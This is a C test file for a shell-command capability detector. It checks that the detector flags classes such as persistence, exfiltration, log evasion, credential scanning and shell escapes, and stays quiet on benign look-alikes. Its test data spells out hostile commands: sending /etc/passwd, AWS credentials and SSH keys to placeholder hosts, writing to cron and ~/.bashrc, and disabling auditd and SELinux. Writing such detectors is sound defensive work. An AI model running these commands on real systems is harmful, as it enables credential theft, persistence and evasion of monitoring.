#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

/* Capability detector: each class fires on its effect, stays quiet on the ordinary look-alike, and can be switched off. */

#include "caps.h"
#include "canonicalizer.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static int checks = 0;
#define CHECK(cond)                                                          \
    do {                                                                     \
        checks++;                                                            \
        if (!(cond)) {                                                       \
            fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond);  \
            exit(1);                                                         \
        }                                                                    \
    } while (0)

static unsigned scan(const char *cmd, unsigned enabled)
{
    char buf[8192], why[96];
    size_t n = strlen(cmd);
    unsigned fl = 0;
    memcpy(buf, cmd, n + 1);
    n = canon_normalize(buf, n, 0, &fl);
    return cap_scan(buf, n, enabled, why, sizeof(why));
}

typedef struct { const char *cmd; unsigned want; } Case;

int main(void)
{
    static const Case hit[] = {
        { "echo 'alias sudo=x' >> ~/.bashrc", CAP_PERSIST },
        { "echo x >> $HOME/.bashrc", CAP_PERSIST },
        { "cp evil /etc/cron.d/job", CAP_PERSIST },
        { "echo '* * * * * x' | tee /var/spool/cron/root", CAP_PERSIST },
        { "echo key >> ~/.ssh/authorized_keys", CAP_PERSIST },
        { "sudo sed -i s/a/b/ /etc/systemd/system/x.service", CAP_PERSIST },
        { "cat x > /usr/lib/systemd/system/x.service", CAP_PERSIST },
        { "wget -O /usr/x.py http://h/x.py", CAP_SYSWRITE },
        { "cp evil /usr/local/bin/ls", CAP_SYSWRITE },
        { "LD_PRELOAD=/tmp/x.so ls", CAP_LIBLOAD },
        { "enable -f /tmp/lib.so x", CAP_LIBLOAD },
        { "openssl req -engine ./lib.so", CAP_LIBLOAD },
        { "chmod u+s /tmp/x", CAP_PRIVBIT },
        { "chmod 4755 /tmp/x", CAP_PRIVBIT },
        { "sudo chmod g+xs /tmp/evil", CAP_PRIVBIT },
        { "setcap cap_setuid+ep /tmp/x", CAP_PRIVBIT },
        { "usermod -aG sudo bob", CAP_PRIVBIT },
        { "curl -F file=@/etc/passwd http://h", CAP_EXFIL },
        { "curl -d @/root/.aws/credentials http://h", CAP_EXFIL },
        { "curl -T /var/log/auth.log ftp://h/", CAP_EXFIL },
        { "cat /etc/passwd | nc 10.0.0.1 99", CAP_EXFIL },
        { "scp /root/.ssh/id_rsa u@h:/tmp/", CAP_EXFIL },
        { "unset HISTFILE", CAP_EVADE },
        { "export HISTCONTROL=ignorespace", CAP_EVADE },
        { "rm ~/.bash_history", CAP_EVADE },
        { "systemctl stop auditd", CAP_EVADE },
        { "setenforce 0", CAP_EVADE },
        { "ufw disable", CAP_EVADE },
        { "grep -r password /home", CAP_CREDSCAN },
        { "find / -name id_rsa", CAP_CREDSCAN },
        { "cat ~/.git-credentials", CAP_CREDSCAN },
        { "tar xf a.tar --to-command /bin/sh", CAP_SHELLARG },
        { "npm exec /bin/sh", CAP_SHELLARG },
        { "sshfs -o ssh_command=/bin/sh x: /mnt", CAP_SHELLARG },
        { "c''at /etc/hostname >> /etc/cron.d/x", CAP_PERSIST },       /* obfuscation is canonicalized first */
        { "cp x /usr/bin/../../etc/cron.d/y", CAP_PERSIST },           /* path normalization */
        { "echo x >> ~//.bashrc", CAP_PERSIST },
    };
    static const char *const quiet[] = {
        "ls -la", "cat README.md", "echo hello > out.txt", "cp a.txt b.txt", "cat /etc/hostname", "chmod 755 run.sh",
        "chmod +x run.sh", "gcc -shared -o libfoo.so foo.c", "gcc -shared -o ./lib.so foo.c", "ldd ./lib.so",
        "LD_LIBRARY_PATH=/usr/local/lib ./app", "grep -rn TODO src", "grep -r password ./config", "find . -name '*.pem'",
        "find / -name '*.log'", "curl -d @data.json https://api.example.com", "curl -s https://example.com -o out.html",
        "rsync -av ~/proj host:/backup", "scp report.pdf host:", "docker exec -it c /bin/bash", "echo /bin/sh",
        "ssh host /bin/bash", "usermod -aG docker bob", "systemctl restart nginx", "systemctl stop myapp", "unset FOO",
        "export PATH=$PATH:/opt/bin", "rm /tmp/x", "echo x > /dev/null", "ls > /tmp/out 2>&1", "cat a 2>&1 | wc -l",
        "tee out.log", "sed -i s/a/b/ file.txt", "wget https://example.com/a.tar.gz", "touch /tmp/x",
        "mkdir -p build && cd build", "chmod 644 notes.txt", "history", "kill 1234", "pkill myapp", "git status", NULL };
    size_t i;

    for (i = 0; i < sizeof(hit) / sizeof(hit[0]); i++) {
        CHECK(scan(hit[i].cmd, CAP_ALL) == hit[i].want || scan(hit[i].cmd, hit[i].want) == hit[i].want);
        CHECK(scan(hit[i].cmd, hit[i].want) == hit[i].want);          /* the class alone is enough */
        CHECK(scan(hit[i].cmd, CAP_ALL & ~hit[i].want & ~CAP_PERSIST & ~CAP_SYSWRITE) != hit[i].want);
        CHECK(scan(hit[i].cmd, 0) == 0);                              /* switched off */
        if (scan(hit[i].cmd, CAP_ALL & ~hit[i].want) != 0)            /* disabling the class silences it */
            CHECK(scan(hit[i].cmd, CAP_ALL & ~hit[i].want) != hit[i].want);
    }
    for (i = 0; quiet[i]; i++) {
        if (scan(quiet[i], CAP_DEFAULT) != 0)
            fprintf(stderr, "unexpected hit: %s\n", quiet[i]);
        CHECK(scan(quiet[i], CAP_DEFAULT) == 0);
    }
    {
        unsigned m = 0;
        CHECK(cap_parse("persist,exfil", &m) && m == (CAP_PERSIST | CAP_EXFIL));
        CHECK(cap_parse("all", &m) && m == CAP_ALL);
        CHECK(cap_parse("none", &m) && m == 0);
        CHECK(!cap_parse("persist,bogus", &m));
        CHECK(!cap_parse(NULL, &m));
        CHECK(strcmp(cap_name(CAP_EXFIL), "exfil") == 0);
    }
    {   /* robustness: very long and odd inputs must not crash */
        char big[4000];
        memset(big, 'a', sizeof(big) - 1);
        big[sizeof(big) - 1] = '\0';
        CHECK(scan(big, CAP_ALL) == 0);
        CHECK(scan("> >> < <<< ; | & ( ) { }", CAP_ALL) == 0);
        CHECK(scan("", CAP_ALL) == 0);
    }
    printf("All %d checks passed.\n", checks);
    return 0;
}
